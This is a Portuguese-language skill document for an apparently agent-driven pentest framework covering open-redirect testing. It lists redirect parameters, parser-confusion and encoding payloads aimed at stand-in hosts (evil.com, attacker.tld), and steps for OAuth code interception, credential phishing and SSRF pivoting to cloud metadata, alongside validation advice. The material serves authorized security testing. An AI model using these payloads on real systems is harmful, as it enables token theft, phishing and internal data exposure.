---
name: open-redirect
description: Teste de open redirect para pivôs de phishing, roubo de token OAuth e bypass de allowlist
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
  origin: strix-agents/vulnerabilities/open_redirect.md
---

# Open Redirect

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Teste de open redirect para pivôs de phishing, roubo de token OAuth e bypass de allowlist

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox Kali ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Open redirects habilitam phishing, roubo de código e token em OAuth/OIDC e bypass de allowlist em fetchers do servidor que seguem redirects. Trate todo destino de redirect como não confiável: canonize e imponha allowlists exatas por scheme, host e path.

### Superfície de ataque

**Redirects dirigidos pelo servidor**
- `Location` de HTTP 3xx

**Redirects dirigidos pelo cliente**
- `window.location`, meta refresh, roteadores de SPA

**Fluxos OAuth/OIDC/SAML**
- `redirect_uri`, `post_logout_redirect_uri`, `RelayState`, `returnTo`/`continue`/`next`

**Cadeias de múltiplos saltos**
- Apenas o primeiro salto é validado

### Alvos de alto valor

- Login/logout, redefinição de senha, fluxos SSO/OAuth
- Gateways de pagamento, links de e-mail, convite/verificação
- Descadastro, troca de idioma/locale
- Redirectors `/out` ou `/r`

### Reconhecimento

#### Pontos de injeção

- Params: `redirect`, `url`, `next`, `return_to`, `returnUrl`, `continue`, `goto`, `target`, `callback`, `out`, `dest`, `back`, `to`, `r`, `u`
- OAuth/OIDC/SAML: `redirect_uri`, `post_logout_redirect_uri`, `RelayState`, `state`
- SPA: `router.push`/`replace`, `location.assign`/`href`, meta refresh, `window.open`
- Headers: `Host`, `X-Forwarded-Host`/`Proto`, `Referer`; eco de Location no servidor

#### Divergências de parser

**Userinfo**
- `https://trusted.com@evil.com` → validadores interpretam o host como trusted.com, o navegador navega para evil.com
- Variantes: `trusted.com%40evil.com`, `a%40evil.com%40trusted.com`

**Barra invertida e barras**
- `https://trusted.com\evil.com`, `https://trusted.com\@evil.com`, `///evil.com`, `/\evil.com`

**Whitespace e controle**
- `http%09://evil.com`, `http%0A://evil.com`, `trusted.com%09evil.com`

**Fragmento e query**
- `trusted.com#@evil.com`, `trusted.com?//@evil.com`, `?next=//evil.com#@trusted.com`

**Unicode e IDNA**
- Punycode/IDN: `truѕted.com` (cirílico), `trusted.com。evil.com` (ponto fullwidth), ponto final

#### Bypasses de codificação

- Dupla codificação: `%2f%2fevil.com`, `%252f%252fevil.com`
- Caixa mista e smuggling de scheme: `hTtPs://evil.com`, `http:evil.com`
- Variantes de IP: decimal 2130706433, octal 0177.0.0.1, hex 0x7f.1, IPv6 `[::ffff:127.0.0.1]`
- Bases de caminho controladas pelo usuário: `/out?url=/\evil.com`

### Vulnerabilidades principais

#### Evasão de allowlist

**Erros comuns**
- Checagens de contains por substring/regex: permitem `trusted.com.evil.com`
- Wildcards: `*.trusted.com` também casa com `attacker.trusted.com.evil.net`
- Falta de pinning de scheme: `data:`, `javascript:`, `file:`, `gopher:` aceitos
- Deriva de caixa/IDN entre validador e navegador

**Validação robusta**
- Canonize com um único parser de URL moderno (WHATWG URL)
- Compare scheme exato, hostname (pós-IDNA) e uma allowlist explícita com prefixos de path exatos opcionais
- Exija HTTPS absoluto; rejeite protocol-relative `//` e schemes desconhecidos

#### OAuth/OIDC/SAML

**Abuso de redirect URI**
- Usar um open redirect em domínio confiável como redirect_uri permite interceptar o código
- Checagens fracas de prefixo/sufixo: `https://trusted.com` → `https://trusted.com.evil.com`
- Path traversal/canonização: `/oauth/../../@evil.com`
- `post_logout_redirect_uri` costuma ser validado com menos rigor

#### Vetores client-side

**Redirects em JavaScript**
- `location.href`/`assign`/`replace` usando entrada do usuário
- Meta refresh `content=0;url=USER_INPUT`
- Roteadores de SPA: `router.push(searchParams.get('next'))`

#### Proxies reversos e gateways

- Host/X-Forwarded-* podem alterar a construção da URL absoluta
- CDNs que seguem redirects para checagem de link podem vazar tokens quando encadeadas

#### Encadeamento com SSRF

- Fetchers do servidor (previewers web, unfurlers de link) seguem 3xx
- Combine com um open redirect em domínio na allowlist para pivotar para alvos internos (169.254.169.254, localhost)

### Cenários de exploração

#### Interceptação de código OAuth

1. Defina redirect_uri como `https://trusted.example/out?url=https://attacker.tld/cb`
2. O IdP envia o código para trusted.example, que redireciona para attacker.tld
3. Troque o código por tokens; demonstre o acesso à conta

#### Fluxo de phishing

1. Envie um link no domínio confiável: `/login?next=https://attacker.tld/fake`
2. A vítima autentica; o navegador navega para a página do atacante
3. Capture credenciais/tokens via UI clonada

#### Evasão interna

1. O unfurler de link no servidor busca `https://trusted.example/out?u=http://169.254.169.254/latest/meta-data`
2. O redirect segue para o metadata; confirme via timing/headers

### Metodologia de teste

1. **Inventarie as superfícies** - Login/logout, redefinição de senha, fluxos SSO/OAuth, gateways de pagamento, links de e-mail
2. **Monte a matriz de teste** - Variantes de scheme × host × path e formas de codificação/unicode
3. **Compare comportamentos** - Validação no servidor vs resultado da navegação no navegador
4. **Teste múltiplos saltos** - Domínio confiável → redirector → externo
5. **Prove o impacto** - Phishing de credencial, interceptação de código OAuth, egresso interno

### Validação

1. Produza uma URL mínima que navegue para um domínio externo pela superfície vulnerável; inclua a captura da barra de endereço completa
2. Mostre o bypass da validação declarada (regex/allowlist) usando variantes de canonização
3. Teste múltiplos saltos: prove que apenas o primeiro é validado e o segundo escapa das restrições
4. Para OAuth/SAML, demonstre a entrega do code/RelayState para um endpoint controlado pelo atacante

### Falsos positivos

- Redirects restritos a caminhos relativos de mesma origem com normalização robusta
- redirect_uri de OAuth pré-registrado exato, com verificador estrito
- Validadores que usam um único parser canônico e comparam host pós-IDNA e scheme
- Prompts ao usuário que mostram o destino final exato antes de navegar

### Impacto

- Roubo de credencial e token via phishing e interceptação OAuth/OIDC
- Exposição de dados internos quando fetchers do servidor seguem redirects
- Bypass de política onde allowlists são aplicadas apenas no primeiro salto
- Erosão de confiança entre aplicações e abuso de marca

### Dicas de especialista

1. Sempre compare a canonização no servidor com a navegação real do navegador; diferenças revelam bypasses
2. Tente userinfo, protocol-relative, Unicode/IDN e variantes numéricas de IP logo de início
3. Em OAuth, priorize `post_logout_redirect_uri` e fluxos menos comentados; costumam ser mais frouxos
4. Exercite múltiplos saltos entre subdomínios e caminhos distintos
5. Para encadeamento com SSRF, mire em serviços conhecidos por seguir redirects
6. Prefira allowlists de origens exatas mais prefixos de path opcionais
7. Mantenha uma suíte curada de payloads de redirect por runtime (Java, Node, Python, Go)

### Resumo

Redirecionamento só é seguro quando o destino final é restringido após a canonização. Imponha origens exatas, verifique salto a salto e trate destinos fornecidos pelo cliente como não confiáveis em todas as stacks.

## Evidência a capturar
- Requisição e resposta HTTP verbatim (par request/response do proxy),
- PoC mínimo executável e os passos exatos de reprodução,
- Resultado observado que prova o impacto (dado vazado, execução, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificação OWASP e evidência vinculada.
